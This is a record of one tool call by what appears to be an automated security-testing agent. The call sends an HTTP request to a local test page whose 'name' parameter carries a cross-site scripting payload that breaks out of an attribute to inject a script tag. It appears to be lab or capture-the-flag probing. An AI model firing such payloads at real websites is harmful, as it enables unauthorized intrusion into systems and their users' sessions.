# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试闭合属性注入 script 标签","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"identifier":"probe_payload1","keyword":"alert","query":{"name":"\"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e"},"timeout":10,"url":"http://127.0.0.1:32970/page"},"identifier":"probe_payload1"}
```

